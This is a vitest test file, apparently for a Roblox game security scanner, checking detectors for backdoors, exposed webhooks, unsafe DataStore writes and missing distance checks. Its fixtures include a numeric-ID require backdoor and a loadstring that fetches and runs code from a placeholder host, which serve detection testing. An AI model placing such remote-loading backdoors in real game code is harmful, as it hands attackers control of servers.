import { describe, expect, it } from "vitest";
import { runScannerEval, scannerMetrics } from "../eval/scanners.js";
import { scanBackdoors } from "../src/scan/backdoor.js";
import { scanExposure } from "../src/scan/exposure.js";
import { auditDataStores } from "../src/scan/datastore.js";
import { scanDistance } from "../src/scan/distance.js";

// Regression guard for the scanner fixtures. The README numbers come from `npm run eval` (eval/SCANNER_RESULTS.md).
describe("scanner eval set", () => {
  const results = runScannerEval();
  for (const sc of ["backdoor", "exposure", "datastore", "distance"]) {
    it(`${sc}: has vulnerable and safe fixtures`, () => {
      const m = scannerMetrics(results, (r) => r.fixture.scanner === sc);
      expect(m.vulnerable).toBeGreaterThanOrEqual(3);
      expect(m.safe).toBeGreaterThanOrEqual(3);
    });
    it(`${sc}: detects every tuning fixture with no false positives`, () => {
      const m = scannerMetrics(results, (r) => r.fixture.scanner === sc && r.fixture.set === "tuning");
      expect(results.filter((r) => r.fixture.scanner === sc && r.fixture.set === "tuning" && r.fixture.group === "vulnerable" && !r.detected).map((r) => r.fixture.file)).toEqual([]);
      expect(m.falsePositives).toBe(0);
    });
  }
});

describe("scanner details", () => {
  it("backdoor: numeric require and loadstring fed from HTTP are critical; normal ModuleScript require is not flagged", () => {
    const r = scanBackdoors([
      { path: "Workspace.Car.Engine.Script", source: "local id = 4815162342\nrequire(id)" },
      { path: "ServerScriptService.Loader", source: 'local H = game:GetService("HttpService")\nloadstring(H:GetAsync("https://example.invalid/x"))()' },
      { path: "ServerScriptService.Main", source: "local M = require(script.Parent.Module)\nM.start()" },
    ]);
    const by = (p: string) => r.findings.filter((f) => f.file === p || f.remote === p);
    expect(by("Workspace.Car.Engine.Script").some((f) => f.severity === "critical")).toBe(true);
    expect(by("ServerScriptService.Loader").some((f) => f.rule === "BACKDOOR_LOADSTRING" && f.severity === "critical")).toBe(true);
    expect(by("ServerScriptService.Main")).toEqual([]);
  });

  it("exposure: a webhook in ReplicatedStorage is critical, in ServerScriptService it is medium, and the secret is masked", () => {
    const hook = 'local URL = "https://discord.com/api/webhooks/123456789012345678/REMOTEGUARD-FAKE-TOKEN-for-tests-only-0000"';
    const pub = scanExposure([{ path: "ReplicatedStorage.Log", class: "ModuleScript", source: hook }]);
    const priv = scanExposure([{ path: "ServerScriptService.Log", class: "ModuleScript", source: hook }]);
    expect(pub.findings[0]).toMatchObject({ rule: "EXPOSED_WEBHOOK", severity: "critical" });
    expect(priv.findings[0]).toMatchObject({ rule: "EXPOSED_WEBHOOK", severity: "medium" });
    expect(JSON.stringify(pub.findings)).not.toContain("FAKE-TOKEN-for-tests-only-0000");
  });

  it("datastore: SetAsync without pcall on player data", () => {
    const r = auditDataStores([{
      path: "ServerScriptService.Data",
      source: 'local DS = game:GetService("DataStoreService"):GetDataStore("P")\ngame.Players.PlayerRemoving:Connect(function(p)\n  DS:SetAsync(p.UserId, {coins = p.leaderstats.Coins.Value})\nend)',
    }]);
    const rules = r.findings.map((f) => f.rule);
    expect(rules).toEqual(expect.arrayContaining(["DS_NO_PCALL", "DS_SETASYNC_PLAYER_DATA", "DS_NO_BINDTOCLOSE"]));
  });

  it("datastore: HttpService:GetAsync is not mistaken for a DataStore call", () => {
    const r = auditDataStores([{
      path: "ServerScriptService.News",
      source: 'local DS = game:GetService("DataStoreService"):GetDataStore("P")\nlocal HttpService = game:GetService("HttpService")\nlocal news = HttpService:GetAsync("https://example.invalid/news")',
    }]);
    expect(r.findings.filter((f) => f.rule === "DS_NO_PCALL")).toEqual([]);
  });

  it("distance: a ProximityPrompt that pays out without a distance check is flagged; with a Magnitude check it is not", () => {
    const bad = 'workspace.Chest.ProximityPrompt.Triggered:Connect(function(player)\n  player.leaderstats.Coins.Value += 50\nend)';
    const good = 'workspace.Chest.ProximityPrompt.Triggered:Connect(function(player)\n  local root = player.Character and player.Character:FindFirstChild("HumanoidRootPart")\n  if not root or (root.Position - workspace.Chest.Position).Magnitude > 12 then return end\n  player.leaderstats.Coins.Value += 50\nend)';
    expect(scanDistance([{ path: "ServerScriptService.Chest", source: bad }]).findings.map((f) => f.rule)).toContain("INTERACTION_NO_DISTANCE_CHECK");
    expect(scanDistance([{ path: "ServerScriptService.Chest", source: good }]).findings).toEqual([]);
  });
});
